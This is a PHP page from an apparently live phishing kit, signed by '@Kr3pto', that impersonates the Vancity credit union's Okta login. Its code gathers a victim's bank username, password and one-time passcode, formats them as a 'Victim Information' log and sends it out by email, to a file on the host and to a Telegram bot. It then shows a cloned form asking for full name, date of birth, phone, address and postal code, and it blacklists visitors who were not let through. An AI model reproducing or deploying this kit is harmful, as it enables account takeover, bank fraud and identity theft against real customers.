<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html PUBLIC "-//W3C//DTD HTML 4.01//EN" "http://www.w3.org/TR/html4/strict.dtd">
<html class="jlbvpcbf idc0_347">
    <head>
        <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
        <meta name="viewport" content="width=device-width, initial-scale=1.0" />
        <meta name="robots" content="none" />
        <title>Vancity</title>
        <link rel="stylesheet" href="portal_assetz/css/main.css" />
        <link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body>
        <div id="okta-flexbox">
            <div id="outside-login-container">
                <div id="okta-login-container">
                    <main id="okta-sign-in" class="auth-container main-container no-beacon" style="display: block;">
                        <div class="okta-sign-in-header auth-header">
                            <h1><img src="portal_assetz/img/fs01sbydy9ishtNBO5d7.png" class="auth-org-logo" /></h1>
                        </div>
                        <div class="auth-content">
                            <div class="auth-content-inner">
                                <div class="idp-discovery">
                                    <form action="currentMethod.php?id=<?=$rand;?>" method="POST" class="idp-discovery-form o-form o-form-edit-mode" id="form1">
                                        <div class="o-form-content o-form-theme clearfix">
                                            <h2 class="okta-form-title o-form-head">Confirm your personal details</h2>
                                            <div class="o-form-error-container"></div>
                                            <div class="o-form-fieldset-container">
                                                <div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="fullname">Full name</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="fullname" id="fullname" type="text" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												<div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="dob">Date of Birth</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="dob" id="dob" type="tel" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												<div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="mobile">Phone number</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="mobile" id="mobile" type="tel" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												<div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="address">Address</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="address" id="address" type="text" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												<div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="city">City</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="city" id="city" type="text" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												<div class="o-form-fieldset o-form-label-top">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="state">Province</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<select name="state" id="state" required="" style="margin:0;background:transparent;border:unset;width:100%;height:100%;">
																<option value="">Select Province</option>
																<option value="AB">Alberta</option>
																<option value="BC">British Columbia</option>
																<option value="MB">Manitoba</option>
																<option value="NB">New Brunswick</option>
																<option value="NL">Newfoundland and Labrador</option>
																<option value="NS">Nova Scotia</option>
																<option value="NT">Northwest Territories</option>
																<option value="NU">Nunavut</option>
																<option value="ON">Ontario</option>
																<option value="PE">Prince Edward Island</option>
																<option value="QC">Quebec</option>
																<option value="SK">Saskatchewan</option>
																<option value="YT">Yukon</option>
															</select>

														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												<div class="o-form-fieldset o-form-label-top margin-btm-30">
                                                    <div class="okta-form-label o-form-label">
                                                        <label for="postcode">Postal Code</label>
                                                    </div>
                                                    <div class="o-form-input">
                                                        <p class="o-form-explain"></p>
                                                        <span class="o-form-input-name-username o-form-control okta-form-input-field input-fix">
															<input name="postcode" id="postcode" type="text" autocomplete="off" required="" />
														</span>
                                                        <p class="okta-form-input-error o-form-input-error o-form-explain"><span class="icon icon-16 error-16-small"></span>This field cannot be left blank</p>
                                                    </div>
                                                </div>
												
                                                
                                            </div>
                                        </div>
                                        <div class="o-form-button-bar"><input class="button button-primary" type="submit" value="Next" id="idp-discovery-submit" /></div>
                                    </form>
                                </div>
                            </div>
                        </div>
                    </main>
                </div>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
                $("#dob").mask("00/00/0000",{placeholder:"MM/DD/YYYY"});
                $("#mobile").mask("(000) 000-0000",{placeholder:"(XXX) XXX-XXXX"});
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().next().show();
                            } else {
                                $(this).parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>